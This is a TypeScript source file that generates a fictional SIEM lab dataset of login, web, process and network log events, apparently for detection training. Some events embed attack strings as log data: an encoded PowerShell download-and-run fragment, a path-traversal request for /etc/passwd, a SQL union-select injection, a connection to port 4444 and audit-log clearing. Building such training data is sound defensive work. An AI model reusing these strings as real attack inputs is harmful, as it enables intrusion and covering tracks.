/**
 * Deterministic, clearly fictional sample corpus.
 *
 * All addresses are from RFC 5737 documentation ranges or private lab ranges.
 * The dataset is generated in code and downloaded as JSONL; it is never
 * fetched from a remote service and never treated as live telemetry.
 */

interface SampleEvent extends Record<string, unknown> {}

const EVENTS: SampleEvent[] = [
  { timestamp: "2026-11-26T08:15:02Z", event_type: "successful_login", username: "alice", source_ip: "192.0.2.10", hostname: "WRKS-01", process: "sshd", event_id: "22", severity: "Low", message: "Accepted password for alice from 192.0.2.10 port 54412 ssh2" },
  { timestamp: "2026-11-26T08:17:44Z", event_type: "web_request", source_ip: "203.0.113.40", hostname: "WEB-01", process: "nginx", method: "GET", uri: "/", status: "200", severity: "Low", message: "GET / HTTP/1.1 200 1421" },
  { timestamp: "2026-11-26T08:20:11Z", event_type: "system_event", hostname: "WRKS-01", process: "systemd", severity: "Low", message: "Started OpenSSH server daemon." },
  { timestamp: "2026-11-26T09:05:31Z", event_type: "privilege_escalation", username: "admin", source_ip: "192.0.2.20", hostname: "ADM-01", process: "sudo", event_id: "4732", severity: "Medium", message: "sudo: admin : TTY=pts/0 ; USER=root ; COMMAND=/usr/bin/id" },
  { timestamp: "2026-11-26T09:12:03Z", event_type: "failed_login", username: "admin", source_ip: "198.51.100.42", hostname: "EDGE-01", process: "sshd", severity: "Medium", message: "Failed password for admin from 198.51.100.42 port 52110 ssh2" },
  { timestamp: "2026-11-26T09:13:18Z", event_type: "failed_login", username: "admin", source_ip: "198.51.100.42", hostname: "EDGE-01", process: "sshd", severity: "Medium", message: "Failed password for admin from 198.51.100.42 port 52114 ssh2" },
  { timestamp: "2026-11-26T09:14:26Z", event_type: "failed_login", username: "admin", source_ip: "198.51.100.42", hostname: "EDGE-01", process: "sshd", severity: "Medium", message: "Failed password for admin from 198.51.100.42 port 52122 ssh2" },
  { timestamp: "2026-11-26T09:15:41Z", event_type: "failed_login", username: "admin", source_ip: "198.51.100.42", hostname: "EDGE-01", process: "sshd", severity: "Medium", message: "Failed password for admin from 198.51.100.42 port 52131 ssh2" },
  { timestamp: "2026-11-26T09:16:52Z", event_type: "failed_login", username: "admin", source_ip: "198.51.100.42", hostname: "EDGE-01", process: "sshd", severity: "Medium", message: "Failed password for admin from 198.51.100.42 port 52144 ssh2" },
  { timestamp: "2026-11-26T09:17:19Z", event_type: "successful_login", username: "admin", source_ip: "198.51.100.42", hostname: "EDGE-01", process: "sshd", severity: "High", message: "Accepted password for admin from 198.51.100.42 port 52148 ssh2" },
  { timestamp: "2026-11-26T10:02:11Z", event_type: "failed_login", username: "root", source_ip: "198.51.100.77", hostname: "EDGE-01", process: "sshd", severity: "Medium", message: "Failed password for invalid user root from 198.51.100.77 port 40001 ssh2" },
  { timestamp: "2026-11-26T10:03:02Z", event_type: "failed_login", username: "admin", source_ip: "198.51.100.77", hostname: "EDGE-01", process: "sshd", severity: "Medium", message: "Failed password for invalid user admin from 198.51.100.77 port 40002 ssh2" },
  { timestamp: "2026-11-26T10:04:18Z", event_type: "failed_login", username: "tester", source_ip: "198.51.100.77", hostname: "EDGE-01", process: "sshd", severity: "Medium", message: "Failed password for invalid user tester from 198.51.100.77 port 40003 ssh2" },
  { timestamp: "2026-11-26T10:05:27Z", event_type: "failed_login", username: "guest", source_ip: "198.51.100.77", hostname: "EDGE-01", process: "sshd", severity: "Medium", message: "Failed password for invalid user guest from 198.51.100.77 port 40004 ssh2" },
  { timestamp: "2026-11-26T10:06:44Z", event_type: "failed_login", username: "oracle", source_ip: "198.51.100.77", hostname: "EDGE-01", process: "sshd", severity: "Medium", message: "Failed password for invalid user oracle from 198.51.100.77 port 40005 ssh2" },
  { timestamp: "2026-11-26T10:07:59Z", event_type: "failed_login", username: "ftp", source_ip: "198.51.100.77", hostname: "EDGE-01", process: "sshd", severity: "Medium", message: "Failed password for invalid user ftp from 198.51.100.77 port 40006 ssh2" },
  { timestamp: "2026-11-26T10:08:35Z", event_type: "failed_login", username: "postgres", source_ip: "198.51.100.77", hostname: "EDGE-01", process: "sshd", severity: "Medium", message: "Failed password for invalid user postgres from 198.51.100.77 port 40007 ssh2" },
  { timestamp: "2026-11-26T10:09:51Z", event_type: "failed_login", username: "sa", source_ip: "198.51.100.77", hostname: "EDGE-01", process: "sshd", severity: "Medium", message: "Failed password for invalid user sa from 198.51.100.77 port 40008 ssh2" },
  { timestamp: "2026-11-26T10:10:40Z", event_type: "failed_login", username: "ubuntu", source_ip: "198.51.100.77", hostname: "EDGE-01", process: "sshd", severity: "Medium", message: "Failed password for invalid user ubuntu from 198.51.100.77 port 40009 ssh2" },
  { timestamp: "2026-11-26T10:11:58Z", event_type: "failed_login", username: "ec2-user", source_ip: "198.51.100.77", hostname: "EDGE-01", process: "sshd", severity: "Medium", message: "Failed password for invalid user ec2-user from 198.51.100.77 port 40010 ssh2" },
  { timestamp: "2026-11-26T10:20:09Z", event_type: "privilege_escalation", username: "admin", source_ip: "192.0.2.20", hostname: "ADM-01", process: "sudo", event_id: "4732", severity: "High", message: "sudo: admin : TTY=pts/0 ; USER=root ; COMMAND=/usr/bin/usermod -aG administrators svc-deploy" },
  { timestamp: "2026-11-26T10:25:33Z", event_type: "successful_login", username: "admin", source_ip: "203.0.113.99", hostname: "UNKNOWN-WS", process: "sshd", severity: "High", message: "Accepted password for admin from 203.0.113.99 port 51022 ssh2" },
  {
    timestamp: "2026-11-26T10:31:07Z",
    event_type: "script_execution",
    severity: "High",
    message: "Process creation: powershell.exe -nop -w hidden -enc SQBFAFgAKAAoAE0AaQBjAHIAbwBzAG8AZgB0AC4AVwBlAGIAUgBlAHEAdQBlAHMAdAApAC4ARABvAHcAbgBsAG8AYQBkAFMAdAByAGkAbgBnACgA",
    Event: {
      System: { EventID: 4688, ComputerName: "WIN-CLIENT-04", TimeCreated: "2026-11-26T10:31:07Z" },
      EventData: {
        SubjectUserName: "svc-deploy",
        CommandLine: "powershell.exe -nop -w hidden -enc SQBFAFgAKAAoAE0AaQBjAHIAbwBzAG8AZgB0AC4AVwBlAGIAUgBlAHEAdQBlAHMAdAApAC4ARABvAHcAbgBsAG8AYQBkAFMAdAByAGkAbgBnACgA",
      },
    },
  },
  { timestamp: "2026-11-26T10:35:41Z", event_type: "network_connection", username: "svc-deploy", source_ip: "192.0.2.20", destination_ip: "198.51.100.201", hostname: "WIN-CLIENT-04", process: "powershell.exe", severity: "Medium", message: "Outbound connection established to 198.51.100.201:4444 by powershell.exe" },
  { timestamp: "2026-11-26T10:37:02Z", event_type: "network_connection", username: "alice", source_ip: "192.0.2.10", destination_ip: "203.0.113.5", hostname: "WRKS-01", process: "curl", severity: "Low", message: "Outbound HTTPS connection to 203.0.113.5:443" },
  { timestamp: "2026-11-26T10:42:19Z", event_type: "web_request", source_ip: "203.0.113.88", destination_ip: "192.0.2.80", hostname: "WEB-01", process: "nginx", method: "GET", uri: "/../../etc/passwd", status: "404", user_agent: "Mozilla/5.0", severity: "Medium", message: "GET /../../etc/passwd HTTP/1.1 404 162" },
  { timestamp: "2026-11-26T10:43:05Z", event_type: "web_request", source_ip: "203.0.113.88", destination_ip: "192.0.2.80", hostname: "WEB-01", process: "nginx", method: "GET", uri: "/search?id=1%27%20union%20select%20username%2Cpassword%20from%20users", status: "500", user_agent: "sqlmap/1.8", severity: "High", message: "GET /search?id=1' union select username,password from users HTTP/1.1 500 812" },
  { timestamp: "2026-11-26T10:50:58Z", event_type: "log_clearing", username: "svc-deploy", hostname: "WIN-DC-01", process: "Security", event_id: "1102", severity: "Critical", message: "The audit log was cleared. Subject: svc-deploy" },
  { timestamp: "2026-11-26T10:51:22Z", event_type: "log_clearing", hostname: "WRKS-01", process: "auditd", severity: "High", message: "auditd stopping: service shutdown requested by uid=0" },
  { timestamp: "2026-11-27T03:12:44Z", event_type: "failed_login", username: "bob", source_ip: "192.0.2.33", hostname: "WRKS-02", process: "sshd", severity: "Medium", message: "Failed password for bob from 192.0.2.33 port 55120 ssh2" },
  { timestamp: "2026-11-27T03:13:11Z", event_type: "successful_login", username: "bob", source_ip: "192.0.2.33", hostname: "WRKS-02", process: "sshd", severity: "Low", message: "Accepted password for bob from 192.0.2.33 port 55124 ssh2" },
  { timestamp: "2026-11-27T08:02:33Z", event_type: "security_alert", hostname: "WIN-CLIENT-04", process: "edr-agent", severity: "High", message: "EDR alert: suspicious process tree following PowerShell execution" },
  { timestamp: "2026-11-27T08:10:19Z", event_type: "web_request", source_ip: "203.0.113.40", hostname: "WEB-01", process: "nginx", method: "POST", uri: "/api/login", status: "401", user_agent: "Mozilla/5.0", severity: "Medium", message: "POST /api/login HTTP/1.1 401 230" },
  { timestamp: "2026-11-27T09:14:08Z", event_type: "successful_login", username: "carol", source_ip: "192.0.2.50", hostname: "WRKS-03", process: "sshd", severity: "Low", message: "Accepted password for carol from 192.0.2.50 port 41010 ssh2" },
  { timestamp: "2026-11-27T09:30:00Z", event_type: "system_event", hostname: "WEB-01", process: "CRON", severity: "Low", message: "CRON[1842]: (root) CMD (/usr/local/bin/backup.sh)" },
  { timestamp: "2026-11-27T10:05:12Z", event_type: "network_connection", username: "carol", source_ip: "192.0.2.50", destination_ip: "203.0.113.5", hostname: "WRKS-03", process: "browser", severity: "Low", message: "Connection established to 203.0.113.5:443" },
  { timestamp: "2026-11-27T10:22:47Z", event_type: "security_alert", hostname: "EDGE-01", process: "waf", severity: "Medium", message: "WAF alert: request blocked by rule SQLI-104 from 203.0.113.88" },
  { timestamp: "2026-11-27T11:00:04Z", event_type: "web_request", source_ip: "203.0.113.40", hostname: "WEB-01", process: "nginx", method: "GET", uri: "/dashboard", status: "200", severity: "Low", message: "GET /dashboard HTTP/1.1 200 2048" },
];

export const SAMPLE_LABEL = "SIMULATED — fictional lab dataset";
export const SAMPLE_FILENAME = "siem-lab-simulated-sample.jsonl";

export const SAMPLE_LOG_TEXT = EVENTS.map((event) =>
  JSON.stringify({ ...event, dataset: "simulated", source: "siem-lab-fictional" }),
).join("\n");

/** Small pasteable examples for each supported ingestion format. */
export const PASTE_EXAMPLES: Record<string, string> = {
  json: JSON.stringify(
    [
      { timestamp: "2026-11-26T09:12:03Z", event_type: "failed_login", username: "demo", source_ip: "198.51.100.10", hostname: "EDGE-01", message: "Failed password for demo" },
      { timestamp: "2026-11-26T09:13:03Z", event_type: "failed_login", username: "demo", source_ip: "198.51.100.10", hostname: "EDGE-01", message: "Failed password for demo" },
    ],
    null,
    2,
  ),
  jsonl: [
    JSON.stringify({ timestamp: "2026-11-26T10:02:11Z", event_type: "failed_login", username: "root", source_ip: "198.51.100.77", message: "Failed password for invalid user root" }),
    JSON.stringify({ timestamp: "2026-11-26T10:03:02Z", event_type: "failed_login", username: "admin", source_ip: "198.51.100.77", message: "Failed password for invalid user admin" }),
  ].join("\n"),
  csv: [
    "timestamp,event_type,username,source_ip,hostname,severity,message",
    "2026-11-26T09:12:03Z,failed_login,demo,198.51.100.10,EDGE-01,Medium,Failed password for demo",
    '"2026-11-26T09:13:03Z","failed_login","demo","198.51.100.10","EDGE-01","Medium","Failed, password for demo"',
  ].join("\n"),
  syslog: [
    "<34>Nov 26 09:12:03 EDGE-01 sshd[1842]: Failed password for invalid user demo from 198.51.100.10 port 51000 ssh2",
    "Nov 26 09:20:11 WRKS-01 systemd[1]: Started OpenSSH server daemon.",
  ].join("\n"),
  auth: [
    "Nov 26 09:12:03 EDGE-01 sshd[1842]: Failed password for invalid user demo from 198.51.100.10 port 51000 ssh2",
    "Nov 26 09:17:19 EDGE-01 sshd[1847]: Accepted password for admin from 198.51.100.10 port 51004 ssh2",
    "Nov 26 10:20:09 ADM-01 sudo: admin : TTY=pts/0 ; USER=root ; COMMAND=/usr/bin/id",
  ].join("\n"),
  linux: [
    "Nov 26 08:20:11 WRKS-01 kernel: [12345] usb 1-1: new device detected",
    "Nov 26 10:51:22 WRKS-01 auditd[900]: auditd stopping: service shutdown requested by uid=0",
  ].join("\n"),
  windows: [
    "Event ID: 4688 ComputerName=WIN-CLIENT-04 SubjectUserName=svc-deploy CommandLine=powershell.exe -nop -w hidden -enc AAAA",
    "Event ID: 1102 ComputerName=WIN-DC-01 SubjectUserName=svc-deploy The audit log was cleared",
  ].join("\n"),
  web: [
    '203.0.113.88 - - [26/Nov/2026:10:42:19 +0000] "GET /../../etc/passwd HTTP/1.1" 404 162 "-" "Mozilla/5.0"',
    '203.0.113.40 - - [27/Nov/2026:11:00:04 +0000] "GET /dashboard HTTP/1.1" 200 2048 "-" "Mozilla/5.0"',
  ].join("\n"),
};
